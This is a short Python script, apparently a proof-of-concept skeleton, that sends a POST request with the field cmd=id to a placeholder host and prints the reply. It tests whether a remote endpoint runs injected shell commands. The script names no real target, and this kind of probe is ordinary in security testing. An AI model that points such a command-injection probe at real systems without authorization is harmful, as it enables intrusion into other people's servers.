#!/usr/bin/env python3
import requests

def main():
    url = "http://target"
    payload = {"cmd": "id"}
    r = requests.post(url, data=payload)
    print(r.text)

if __name__ == "__main__":
    main()
